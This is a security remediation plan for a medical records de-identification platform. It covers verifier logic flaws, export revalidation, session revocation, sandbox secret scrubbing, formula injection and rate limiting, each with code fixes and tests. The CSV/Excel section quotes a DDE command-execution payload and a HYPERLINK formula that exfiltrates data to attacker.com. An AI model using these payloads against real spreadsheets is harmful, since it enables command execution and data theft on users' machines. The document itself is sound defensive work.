# MEDSECURE — SECURITY REMEDIATION & ENGINEERING IMPLEMENTATION PLAN

**Date:** November 24, 2026  
**Document ID:** MEDSHIELD-ENG-REMED-2026-01  
**Classification:** Engineering Specification / Mandatory Deliverable  
**Author:** Cybersecurity Architecture & Engineering Review Board  

---

## 1. Executive Implementation Summary

This engineering plan provides concrete, actionable implementation specifications to remediate all 11 security findings and architectural risks identified during the Red Team Security Assessment of MedSecure.

Each specification contains exact file locations, root cause analyses, attack mechanics, surgical code solutions, regression test requirements, and acceptance criteria.

### Priority Tier Overview
- **P0: Immediate Release Blockers:** Must be fixed before any staging or internal multi-user deployment.
- **P1: Critical Security Improvements:** Must be resolved before processing any confidential patient records.
- **P2: Important Hardening:** Production deployment requirements for multi-node scalability and client workstations.
- **P3: Additional Security Improvements:** Defense-in-depth and logging enhancements.
- **P4: Long-Term Architectural Enhancements:** Enterprise-grade containerized isolation and infrastructure evolution.

---

## 2. Priority Roadmap & Phasing Matrix

```
[ Phase 1: Immediate Verification & Export Hardening (P0) ]
  ├── FIX-SEC-01: Fix Verifier Decision Logic Flaw in verifier.py
  ├── FIX-SEC-05: Enforce Fresh State & Digest Validation in download_export()
  └── FIX-SEC-08: Correct Leak Precedence Over Incomplete Checks in verifier.py
        │
        ▼
[ Phase 2: Session & Identity Invalidation (P1) ]
  ├── FIX-SEC-02: Implement Server-Side Local Token Revocation / Timestamp Check
  ├── FIX-SEC-03: Implement Token Invalidation on Password Change
  └── FIX-SEC-04: Sanitize Worker Environment Variables in sandbox.py
        │
        ▼
[ Phase 3: Ingestion & Export Format Hardening (P2) ]
  ├── FIX-SEC-06: CSV Formula Injection Sanitization in structured.py
  ├── FIX-SEC-07: Excel Formula Injection Sanitization in structured.py
  └── FIX-SEC-09: Distributed Redis-Backed Sliding Window Rate Limiting
        │
        ▼
[ Phase 4: Long-Term Infrastructure & Boundary Hardening (P3/P4) ]
  ├── FIX-SEC-10: Enforce PostgreSQL Verification in Deployment Pipelines
  ├── FIX-SEC-11: Structured Context Logging for Free-Form Clinical Strings
  └── FIX-SEC-12: Containerized Worker Sandbox (Docker / gVisor)
```

---

## 3. Detailed Engineering Remediation Specifications

---

### FINDING P0-01 (SEC-01): Verification Decision Logic Accepting Failed Required Check

1. **Finding ID:** `SEC-01`
2. **Title:** Verification Decision Logic Accepting Failed Required Check
3. **Severity:** **CRITICAL (CVSS 9.1)**
4. **Confidence:** High (Verified via automated test `TEST-VERIF-01`)
5. **Affected Subsystem:** Verification Engine
6. **Exact File Paths:** `backend/medshield/verify/verifier.py` (`decide()`, lines 174–181)
7. **Root Cause:** In `verifier.py`, `decide()` checks:
   ```python
   if any(c.required and c.status in ("error", "skipped") for c in checks):
       return Outcome.INCOMPLETE
   if any(i.severity == "leak" for i in issues):
       return Outcome.LEAK
   if any(i.severity == "review" for i in issues):
       return Outcome.HITL
   return Outcome.PASSED
   ```
   If a check has `required=True` and `status="failed"`, but has an empty `issues` list, `decide()` fails to catch it under `("error", "skipped")` and falls through to `Outcome.PASSED`.
8. **Attack Scenario:** A custom or third-party format structure check flags a corruption or compliance failure by setting `status="failed"` on a `CheckResult` with a string detail message but without constructing an `Issue` instance. The verifier treats the document as `PASSED_REQUIRED_CHECKS`, transitioning an unverified file into `AWAITING_APPROVAL` and allowing export.
9. **Confidentiality Impact:** Critical (Unverified document containing residual PII can be exported).
10. **Integrity Impact:** High (Corrupted document approved as valid).
11. **Availability Impact:** None.
12. **Proposed Solution:** In `verifier.py`, update `decide()` to explicitly catch `c.status == "failed"` on required checks:
   ```python
   def decide(checks: list[CheckResult], issues: list[Issue]) -> Outcome:
       # Priority 1: A confirmed leak always takes precedence
       if any(i.severity == "leak" for i in issues):
           return Outcome.LEAK
       # Priority 2: Any failed required check blocks release
       if any(c.required and c.status == "failed" for c in checks):
           return Outcome.LEAK
       # Priority 3: Any required check that errored or skipped makes verification incomplete
       if any(c.required and c.status in ("error", "skipped") for c in checks):
           return Outcome.INCOMPLETE
       # Priority 4: Human-in-the-loop review
       if any(i.severity == "review" for i in issues):
           return Outcome.HITL
       return Outcome.PASSED
   ```
13. **Required Architectural Changes:** None. Purely internal function logic update.
14. **Dependencies / Infrastructure Required:** None.
15. **Existing Functionality Affected:** Ensures failing checks fail closed. No valid documents affected.
16. **Regression Tests:** Add unit test in `backend/tests/test_protect_verify.py` asserting `decide([CheckResult(required=True, status="failed", issues=[])], []) == Outcome.LEAK`.
17. **Acceptance Criteria:** `decide()` returns `Outcome.LEAK` for any required check with `status == "failed"`, regardless of `issues` list length.
18. **Rollback Considerations:** Zero risk; trivial rollback.
19. **Implementation Priority:** **P0 (Immediate Release Blocker)**
20. **Estimated Engineering Complexity:** Low (15 minutes).

---

### FINDING P0-02 (SEC-05): Export Download Not Re-Validating Document State and Integrity

1. **Finding ID:** `SEC-05`
2. **Title:** Export Download Not Re-Validating Document State and Integrity
3. **Severity:** **HIGH (CVSS 8.3)**
4. **Confidence:** High (Verified via code audit `TEST-EXPORT-02`)
5. **Affected Subsystem:** Export Subsystem
6. **Exact File Paths:** `backend/medshield/services.py` (`download_export()`, lines 548–565)
7. **Root Cause:** `download_export(s, p, export_id)` retrieves the `Export` record, validates ownership and expiration, but does NOT re-query or verify that `doc.state == "APPROVED_FOR_EXPORT"`, nor does it verify `hashlib.sha256(data).hexdigest() == exp.sha256`.
8. **Attack Scenario:** A document is approved and an export link is generated. Later, a security officer discovers a flaw or quarantines/shreds the document. If the export link has not expired, an authorized user or compromised clinician can still download the previously exported artifact from `/api/documents/exports/{id}/download`.
9. **Confidentiality Impact:** High (Quarantined or revoked clinical data released).
10. **Integrity Impact:** High (Tampered on-disk export blob served without digest verification).
11. **Availability Impact:** None.
12. **Proposed Solution:** In `backend/medshield/services.py`, update `download_export`:
   ```python
   def download_export(s: Session, p: Principal, export_id: str) -> tuple[bytes, str, Document]:
       exp = s.get(Export, export_id)
       if exp is None or exp.tenant_id != p.tenant_id:
           raise NotFound("export not found")
       if exp.created_by != p.user_id and p.role != "privacy_officer":
           raise Denied("export link belongs to another user")
       expires = exp.expires_at if exp.expires_at.tzinfo else exp.expires_at.replace(tzinfo=now().tzinfo)
       if expires < now():
           raise Conflict("export link expired; create a new export")
       doc = s.get(Document, exp.document_id)
       if doc is None or doc.state != "APPROVED_FOR_EXPORT":
           raise Conflict(f"document is {doc.state if doc else 'missing'}; export download is revoked")
       if not alerts.rate_check(p.user_id, "download"):
           alerts.raise_alert(s, p.tenant_id, "medium", "download_rate", p.user_id, exp.document_id)
           raise Denied("download rate limit reached")
       data = blobs.get(s, p.tenant_id, exp.object_id)
       if hashlib.sha256(data).hexdigest() != exp.sha256:
           alerts.raise_alert(s, p.tenant_id, "high", "export_integrity_mismatch", p.user_id, exp.document_id)
           raise Conflict("export file integrity verification failed; download blocked")
       exp.downloads += 1
       touch(s, p, doc, "download")
       return data, f"medshield-{doc.id[:8]}-{doc.policy}{doc.extension}", doc
   ```
13. **Required Architectural Changes:** None.
14. **Dependencies / Infrastructure Required:** None.
15. **Existing Functionality Affected:** Normal exports continue to work seamlessly. Only downloads for revoked/altered documents are blocked.
16. **Regression Tests:** Test downloading an export after setting `doc.state = "QUARANTINED"`, expecting HTTP 409.
17. **Acceptance Criteria:** `download_export()` raises `Conflict` if `doc.state != 'APPROVED_FOR_EXPORT'` or if `sha256(data) != exp.sha256`.
18. **Rollback Considerations:** Zero risk.
19. **Implementation Priority:** **P0 (Immediate Release Blocker)**
20. **Estimated Engineering Complexity:** Low (30 minutes).

---

### FINDING P0-03 (SEC-08): Verification Leak Masking Flaw

1. **Finding ID:** `SEC-08`
2. **Title:** Verification Leak Masking Flaw
3. **Severity:** **MEDIUM (CVSS 6.5)**
4. **Confidence:** High (Verified via test `TEST-VERIF-02`)
5. **Affected Subsystem:** Verification Engine
6. **Exact File Paths:** `backend/medshield/verify/verifier.py` (`decide()`)
7. **Root Cause:** In `verifier.py`, `decide()` evaluates `any(c.required and c.status in ("error", "skipped"))` before `any(i.severity == "leak")`. If a document has an active leak, but OCR rescan fails (e.g. missing tesseract binary), the verifier returns `Outcome.INCOMPLETE` instead of `Outcome.LEAK`.
8. **Attack Scenario:** A document with a leaked patient name fails an auxiliary OCR check. The document is flagged as `VERIFICATION_INCOMPLETE` ("A required verification check could not run; release is blocked"). The security team and privacy officer are not alerted to an active leak in the file.
9. **Confidentiality Impact:** Medium (Obscures confirmed leaks from security monitoring).
10. **Integrity Impact:** Low.
11. **Availability Impact:** None.
12. **Proposed Solution:** Solved together with `SEC-01` by placing `any(i.severity == "leak" for i in issues)` at the very top of `decide()`.
13. **Required Architectural Changes:** None.
14. **Dependencies / Infrastructure Required:** None.
15. **Existing Functionality Affected:** Ensures leaks are escalated immediately.
16. **Regression Tests:** Verify `decide([CheckResult(required=True, status="error")], [Issue(severity="leak")]) == Outcome.LEAK`.
17. **Acceptance Criteria:** Any present leak issue produces `Outcome.LEAK` regardless of other checks.
18. **Rollback Considerations:** None.
19. **Implementation Priority:** **P0 (Immediate Release Blocker)**
20. **Estimated Engineering Complexity:** Included in `SEC-01`.

---

### FINDING P1-01 (SEC-02): Stateless Local Session Token Invalidation Flaw

1. **Finding ID:** `SEC-02`
2. **Title:** Stateless Local Session Token Replay After Logout
3. **Severity:** **HIGH (CVSS 8.1)**
4. **Confidence:** High (Verified via test `TEST-AUTH-02`)
5. **Affected Subsystem:** Authentication Subsystem
6. **Exact File Paths:**
   - `backend/medshield/storage/db.py` (`User` model)
   - `backend/medshield/api/routers/auth.py` (`logout()`)
   - `backend/medshield/api/deps.py` (`principal()`)
7. **Root Cause:** Local JWT tokens are signed statelessly via HS256. `/api/auth/logout` clears browser cookies via HTTP response headers, but does not record revoked tokens or logout timestamps on the server.
8. **Attack Scenario:** An attacker intercepts a clinician's `ms_session` cookie on a shared hospital terminal. The clinician clicks "Sign Out". The attacker replays the captured `ms_session` cookie in `curl` or Postman to `/api/documents` and gains full access for up to 30 minutes.
9. **Confidentiality Impact:** High (Unauthorized access to patient data).
10. **Integrity Impact:** High (Ability to modify review findings).
11. **Availability Impact:** None.
12. **Proposed Solution:** Add a `logged_out_at` or `token_version` integer column to the `User` table.
   - On `logout()`, update `u.token_version = (u.token_version or 1) + 1` or `u.logged_out_at = now()`.
   - In `issue()`, embed `"ver": p.token_version` in the JWT payload.
   - In `deps.py` `principal()`, verify `if d.get("ver", 1) != u.token_version: raise HTTPException(401, "Session invalidated. Sign in again.")`.
13. **Required Architectural Changes:** Add column to `User` model; forward migration in `_ensure_columns()`.
14. **Dependencies / Infrastructure Required:** None. Works on SQLite and PostgreSQL without Redis.
15. **Existing Functionality Affected:** Active sessions cleanly terminate on logout.
16. **Regression Tests:** `TEST-AUTH-02` replaying token after logout must return HTTP 401.
17. **Acceptance Criteria:** Replaying a captured JWT cookie after calling `/api/auth/logout` returns HTTP 401.
18. **Rollback Considerations:** Zero risk; token version defaults to 1.
19. **Implementation Priority:** **P1 (Critical Security Improvement)**
20. **Estimated Engineering Complexity:** Medium (1 to 2 hours).

---

### FINDING P1-02 (SEC-03): Lack of Token Revocation on Password Change

1. **Finding ID:** `SEC-03`
2. **Title:** Lack of Token Revocation on User Password Change
3. **Severity:** **HIGH (CVSS 7.8)**
4. **Confidence:** High (Verified via test `TEST-AUTH-03`)
5. **Affected Subsystem:** Authentication Subsystem
6. **Exact File Paths:**
   - `backend/medshield/api/routers/auth.py` (`change_password()`)
   - `backend/medshield/api/deps.py` (`principal()`)
7. **Root Cause:** When `change_password()` executes, `u.password_hash` is updated, but previously issued tokens retain their validity until `exp`.
8. **Attack Scenario:** An employee suspects credential theft and changes their password. An active attacker holding an earlier session token continues querying the API unimpeded.
9. **Confidentiality Impact:** High.
10. **Integrity Impact:** High.
11. **Availability Impact:** None.
12. **Proposed Solution:** In `change_password()`, increment `u.token_version += 1` alongside updating `u.password_hash`.
13. **Required Architectural Changes:** Reuses the `token_version` mechanism implemented for `SEC-02`.
14. **Dependencies / Infrastructure Required:** None.
15. **Existing Functionality Affected:** Forces re-login across all active sessions upon password rotation.
16. **Regression Tests:** Attempting API request with pre-password-change token returns HTTP 401.
17. **Acceptance Criteria:** Any pre-existing token is rejected immediately once the password changes.
18. **Rollback Considerations:** None.
19. **Implementation Priority:** **P1 (Critical Security Improvement)**
20. **Estimated Engineering Complexity:** Low (covered by `SEC-02` design).

---

### FINDING P1-03 (SEC-04): Sandbox Parser Worker Host & Secret Exposure

1. **Finding ID:** `SEC-04`
2. **Title:** Sandbox Parser Worker Host & Secret Exposure
3. **Severity:** **HIGH (CVSS 8.2)**
4. **Confidence:** High (Verified via test `TEST-UPL-06`)
5. **Affected Subsystem:** Sandbox Subsystem
6. **Exact File Paths:** `backend/medshield/sandbox.py` (`_init_worker()`)
7. **Root Cause:** Child workers spawned by `ProcessPoolExecutor` inherit the complete parent process environment (`os.environ`), including `MEDSHIELD_MASTER_KEY` and Google Cloud credentials, and run with full host filesystem read access.
8. **Attack Scenario:** A parser vulnerability (e.g. MuPDF arbitrary read or Tesseract buffer overflow) is triggered via a crafted PDF. The exploit reads memory or `os.environ` to exfiltrate `MEDSHIELD_MASTER_KEY`, compromising all envelope-encrypted records.
9. **Confidentiality Impact:** Critical (Exposure of master cryptographic keys).
10. **Integrity Impact:** High.
11. **Availability Impact:** Medium.
12. **Proposed Solution:**
   - **Step 1 (Immediate In-Process Hardening):** In `_init_worker()`, explicitly scrub sensitive environment variables from the child worker:
     ```python
     for secret_key in ("MEDSHIELD_MASTER_KEY", "MEDSHIELD_DB_PASSWORD", "GOOGLE_APPLICATION_CREDENTIALS",
                        "FIREBASE_PROJECT_ID", "MEDSHIELD_DATABASE_URL"):
         os.environ.pop(secret_key, None)
     ```
   - **Step 2 (Architectural Hardening):** In Docker environments, execute parser jobs inside an ephemeral worker container or separate unprivileged worker service communicating over gRPC/pipes.
13. **Required Architectural Changes:** Environment scrubbing inside `_init_worker()`.
14. **Dependencies / Infrastructure Required:** Python standard library `os.environ`.
15. **Existing Functionality Affected:** None; parser functions (`analyze`, `protect`, `verify`) take byte buffers and require no environment keys or DB access.
16. **Regression Tests:** Execute `sandbox.run(lambda: "MEDSHIELD_MASTER_KEY" in os.environ)` and assert `False`.
17. **Acceptance Criteria:** `os.environ` inside the worker contains zero application secrets.
18. **Rollback Considerations:** None.
19. **Implementation Priority:** **P1 (Critical Security Improvement)**
20. **Estimated Engineering Complexity:** Low for Step 1 (30 minutes); Medium for Step 2.

---

### FINDING P2-01 (SEC-06 & SEC-07): CSV and Excel Formula Injection (CWE-1236)

1. **Finding ID:** `SEC-06` / `SEC-07`
2. **Title:** CSV and Excel Formula Injection
3. **Severity:** **MEDIUM (CVSS 6.8)**
4. **Confidence:** High (Verified via tests `TEST-UPL-04` and `TEST-UPL-05`)
5. **Affected Subsystem:** Structured Format Handlers
6. **Exact File Paths:** `backend/medshield/formats/structured.py` (`CsvHandler.rebuild()`, `XlsxHandler.rebuild()`)
7. **Root Cause:** Rebuilders output cell values without escaping leading characters that trigger formula execution in spreadsheet applications (`=`, `+`, `-`, `@`, `\t`, `\r`).
8. **Attack Scenario:** An attacker uploads a medical CSV containing `=cmd|' /C calc'!A0` or `=HYPERLINK("http://attacker.com?leak="&A2)`. An authorized researcher exports the de-identified cohort and opens the CSV in Excel. Excel prompts the user to enable macros or silently executes external data connections.
9. **Confidentiality Impact:** High (Exfiltration of clinical spreadsheet data via external link formulas).
10. **Integrity Impact:** High (Local command execution on client workstation).
11. **Availability Impact:** Low.
12. **Proposed Solution:** In `structured.py`, add a formula sanitizer:
   ```python
   def _sanitize_formula(val: Any) -> Any:
       if isinstance(val, str) and val and val[0] in ("=", "+", "-", "@", "\t", "\r"):
           return "'" + val
       return val
   ```
   Apply `_sanitize_formula()` to all cell values in `CsvHandler.rebuild()` and `XlsxHandler.rebuild()`.
13. **Required Architectural Changes:** None.
14. **Dependencies / Infrastructure Required:** None.
15. **Existing Functionality Affected:** Prevents formula execution while preserving displayed text in Excel/Calc.
16. **Regression Tests:** Verify that rebuilding a CSV containing `=cmd|...` produces `'=cmd|...`.
17. **Acceptance Criteria:** All exported CSV and XLSX cells beginning with formula triggers are prefixed with `'`.
18. **Rollback Considerations:** None.
19. **Implementation Priority:** **P2 (Important Hardening)**
20. **Estimated Engineering Complexity:** Low (45 minutes).

---

### FINDING P2-02 (SEC-09): Process-Local In-Memory Rate Limiting

1. **Finding ID:** `SEC-09`
2. **Title:** Process-Local In-Memory Rate Limiting
3. **Severity:** **MEDIUM (CVSS 5.3)**
4. **Confidence:** High (Verified via code audit `TEST-REG-RATE`)
5. **Affected Subsystem:** Security Alerts & Rate Limiter
6. **Exact File Paths:** `backend/medshield/security/alerts.py` (`rate_check()`, lines 14–49)
7. **Root Cause:** Rate limiting is implemented with an in-process `threading.Lock()` and `defaultdict(deque)`. It does not share state across multiple Uvicorn worker processes and resets upon process restart.
8. **Attack Scenario:** An attacker executes a credential brute-force attack against `/api/auth/login` by cycling requests across 4 Uvicorn worker processes, quadrupling the allowable attempt limit, or restarts the container to reset rate counts.
9. **Confidentiality Impact:** Medium.
10. **Integrity Impact:** None.
11. **Availability Impact:** Medium.
12. **Proposed Solution:** Refactor `alerts.py` to support an optional Redis backend via sliding-window sorted sets (`ZADD`, `ZREMRANGEBYSCORE`, `ZCARD`), falling back to memory when Redis is unconfigured.
13. **Required Architectural Changes:** Introduce Redis connection pooling in `alerts.py`.
14. **Dependencies / Infrastructure Required:** `redis-py` (optional dependency), Redis instance in `docker-compose.yml`.
15. **Existing Functionality Affected:** Provides consistent rate limiting across clusters.
16. **Regression Tests:** Validate rate limiting across 2 distinct client processes against a shared Redis test instance.
17. **Acceptance Criteria:** Rate counters persist and increment atomically across distinct server processes.
18. **Rollback Considerations:** Can fall back to in-memory mode if Redis connection fails.
19. **Implementation Priority:** **P2 (Important Hardening)**
20. **Estimated Engineering Complexity:** Medium (2 to 3 hours).

---

### FINDING P3-01 (SEC-10): SQLite Lack of Kernel-Enforced Row-Level Security

1. **Finding ID:** `SEC-10`
2. **Title:** SQLite Lack of Kernel-Enforced Row-Level Security
3. **Severity:** **HIGH (Architectural Risk)**
4. **Confidence:** High (Verified via `TEST-IDOR-05`)
5. **Affected Subsystem:** Database Layer
6. **Exact File Paths:** `backend/medshield/storage/db.py` (`init_db()`)
7. **Root Cause:** SQLite 3 has no Row-Level Security engine. Multi-tenant isolation in SQLite depends entirely on application-level `WHERE tenant_id = ...` queries.
8. **Attack Scenario:** If a staging or pilot deployment runs with SQLite instead of PostgreSQL, any developer-introduced query omitting tenant filtering exposes all tenant records.
9. **Confidentiality Impact:** Critical if deployed with SQLite in multi-tenant production.
10. **Proposed Solution:** In `config.py` and `app.py`, enforce an explicit environment check: if `ENV == "production"`, refuse to boot if `settings().is_postgres` is `False`.
11. **Implementation Priority:** **P3 (Production Readiness Gate)**
12. **Estimated Engineering Complexity:** Low (30 minutes).

---

### FINDING P3-02 (SEC-11): Free-Form Patient Name Log Scrubbing Gap

1. **Finding ID:** `SEC-11`
2. **Title:** Free-Form Patient Name Log Scrubbing Gap
3. **Severity:** **MEDIUM (CVSS 4.3)**
4. **Confidence:** High (Verified via `TEST-LEAK-LOGS`)
5. **Affected Subsystem:** Logging Subsystem
6. **Exact File Paths:** `backend/medshield/security/logscrub.py` (`scrub()`, lines 18–30)
7. **Root Cause:** To avoid the latency of full NER (spaCy) on high-frequency log streams, `logscrub.py` only redacts names preceded by explicit label patterns (`patient:`, `name:`, `pt =`). Free-form conversational strings containing patient names survive scrubbing.
8. **Attack Scenario:** An unhandled exception or debug statement logs a clinical sentence (e.g. `"Failed to process intake note for Ram Kumar Sharma"`). The log file captures the patient name in plaintext.
9. **Confidentiality Impact:** Medium.
10. **Proposed Solution:** Enforce structured logging conventions across all handlers, disallowing raw string formatting of patient identifiers. Add common clinical verbs to the label regex (e.g. `r"(?i)\b(?:patient|pt|name|for|regarding)\s*[:= ]\s*..."`).
11. **Implementation Priority:** **P3 (Defense-in-Depth)**
12. **Estimated Engineering Complexity:** Low (1 hour).

---

## 4. Remediation Verification & Acceptance Protocol

After implementing each fix, the following verification protocol must be executed:
1. Run the Red Team test harness: `.venv/bin/python scripts/run_full_red_team_audit.py`.
2. Confirm that all 42 tests report **PASS = 42, FAIL = 0, PARTIAL = 0**.
3. Run the complete backend test suite: `.venv/bin/pytest backend/tests/`.
4. Run the end-to-end pipeline test: `.venv/bin/python scripts/reproduce_and_test_pipeline.py`.
5. Execute the breach drill: `.venv/bin/python -m medshield.security.breach_drill` to verify zero plaintext leakage across storage and database files.
